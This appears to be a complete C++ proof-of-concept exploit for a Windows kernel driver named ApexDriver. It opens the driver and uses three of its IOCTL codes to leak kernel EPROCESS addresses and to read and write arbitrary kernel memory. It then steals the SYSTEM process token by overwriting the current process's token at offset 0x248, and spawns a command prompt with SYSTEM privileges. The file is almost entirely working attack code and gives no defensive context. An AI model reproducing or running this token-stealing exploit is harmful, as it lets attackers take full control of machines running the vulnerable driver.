#include <iostream>
#include <Windows.h>


void printLastErrorMessage(const char* customMessage) {
    DWORD errorCode = GetLastError(); // Retrieve the last error code
    if (errorCode == 0) {
        printf("%s: No error.\n", customMessage);
        return;
    }

    LPVOID errorMsgBuffer = NULL;

    // Format the error message from the system
    DWORD size = FormatMessageA(
        FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL,                       // No source, use system message table
        errorCode,                  // Error code
        MAKELANGID(LANG_NEUTRAL, SUBLANG_DEFAULT), // Default language
        (LPSTR)&errorMsgBuffer,     // Output buffer
        0,                          // Minimum size
        NULL                        // No arguments
    );

    if (size == 0) {
        printf("%s: Unknown error code %lu.\n", customMessage, errorCode);
    }
    else {
        // Remove trailing newlines from the system message
        char* msg = (char*)errorMsgBuffer;
        for (char* p = msg; *p; p++) {
            if (*p == '\r' || *p == '\n') {
                *p = '\0';
                break;
            }
        }
        printf("%s: (Error %lu) %s\n", customMessage, errorCode, msg);
    }

    // Free the buffer allocated by FormatMessage
    if (errorMsgBuffer) {
        LocalFree(errorMsgBuffer);
    }
}

ULONGLONG readQWORD(ULONGLONG addr, HANDLE driver, PULONGLONG readBuf)
{
    ULONG IoControlCode = 0x223c00;
    PULONGLONG inBuf = readBuf;
    ULONG inBufLength = sizeof(ULONGLONG);
    PULONGLONG outBuf = ((PULONGLONG)((ULONGLONG)readBuf + 0x1000));
    ULONG outBufLength = sizeof(ULONGLONG);
    ULONG lpBytesReturned;

    inBuf[0] = addr;

    BOOL triggerIOCTL;
    triggerIOCTL = DeviceIoControl(driver, IoControlCode, inBuf, inBufLength, outBuf, outBufLength, &lpBytesReturned, NULL);
    if (!triggerIOCTL)
    {
        printLastErrorMessage("[!] Failed to read QWORD");
        exit(1);
    }

    ULONGLONG result = outBuf[0];
    return result;
}

ULONGLONG leakEProcess(ULONG pid, HANDLE driver, PULONGLONG inBuff)
{
    ULONG IoControlCode = 0x2237fc;
    PULONGLONG inBuf = inBuff;
    ULONG inBufLength = sizeof(ULONGLONG);
    PULONGLONG outBuf = ((PULONGLONG)((ULONGLONG)inBuff + 0x1000));
    ULONG outBufLength = sizeof(ULONGLONG);
    ULONG lpBytesReturned;

    inBuf[0] = pid;

    BOOL triggerIOCTL;
    triggerIOCTL = DeviceIoControl(driver, IoControlCode, inBuf, inBufLength, outBuf, outBufLength, &lpBytesReturned, NULL);
    if (!triggerIOCTL)
    {
        printLastErrorMessage("[!] Failed to retrieve EPROCCESS");
        exit(1);
    }

    ULONGLONG result = outBuf[0];
    return result;
}

VOID writeQWORD(ULONGLONG addr, HANDLE driver, PULONGLONG readBuf, ULONGLONG what)
{
    ULONG IoControlCode = 0x223c04;
    PULONGLONG inBuf = readBuf;
    ULONG inBufLength = 0x10;
    PULONGLONG outBuf = ((PULONGLONG)((ULONGLONG)readBuf + 0x1000));
    ULONG outBufLength = sizeof(ULONGLONG);
    ULONG lpBytesReturned;

    ((PULONGLONG)inBuf)[0] = addr;
    ((PULONGLONG)((ULONGLONG)inBuf + 0x08))[0] = what;


    BOOL triggerIOCTL;
    triggerIOCTL = DeviceIoControl(driver, IoControlCode, inBuf, inBufLength, outBuf, outBufLength, &lpBytesReturned, NULL);
    if (!triggerIOCTL)
    {
        printLastErrorMessage("[!] Failed to write QWORD");
        exit(1);
    }

    ULONGLONG result = outBuf[0];
    return;

}

int main()
{

    HANDLE apexHandle = CreateFile(L"\\\\.\\ApexDriver", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, NULL, NULL);
    if (apexHandle == INVALID_HANDLE_VALUE)
    {
        printLastErrorMessage("[!] Failed to open file");
        exit(1);
    }
    printf("[+] Successfully obtained the driver handle.\n");

    PULONGLONG readBuf = (PULONGLONG)VirtualAlloc((PULONGLONG)0x000000001a000000, 0x2000, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (readBuf == NULL)
    {
        printLastErrorMessage("[!] Failed to allocate buffer memory");
        exit(1);
    }
    memset((PULONGLONG)0x000000001a000000, 0x00, 0x1000);
    memset((PULONGLONG)0x000000001a001000, 0x00, 0x1000);
    printf("[+] Allocated buffer memory: 0x%llx\n", readBuf);

    ULONG pid = GetCurrentProcessId();
    printf("[+] Current Process Id: %lu\n", pid);
    ULONGLONG eProcess = leakEProcess(pid, apexHandle, readBuf);
    printf("[+] Current EPROCESS located at: 0x%llx\n", eProcess);

    ULONG sPid = 0x4;
    ULONGLONG seProcess = leakEProcess(sPid, apexHandle, readBuf);
    printf("[+] SYSTEM EPROCESS located at: 0x%llx\n", seProcess);
    
    ULONGLONG sToken = readQWORD(seProcess + 0x248, apexHandle, readBuf);
    printf("[+] SYSTEM token: 0x%llx\n", sToken);

    writeQWORD(eProcess + 0x248, apexHandle, readBuf, sToken);
    printf("[+] SYSTEM token written to current EPROCESS\n");

    const char* notcmd = "start cmd.exe";

    system(notcmd);

    if (!VirtualFree(readBuf, 0, MEM_RELEASE))
    {
        printLastErrorMessage("[!] Release of readBuf failed");
        return 1;
    }

    if (!CloseHandle(apexHandle))
    {
        printLastErrorMessage("[!] Release of driver handle failed");
        return 1;
    }

    return 0;
}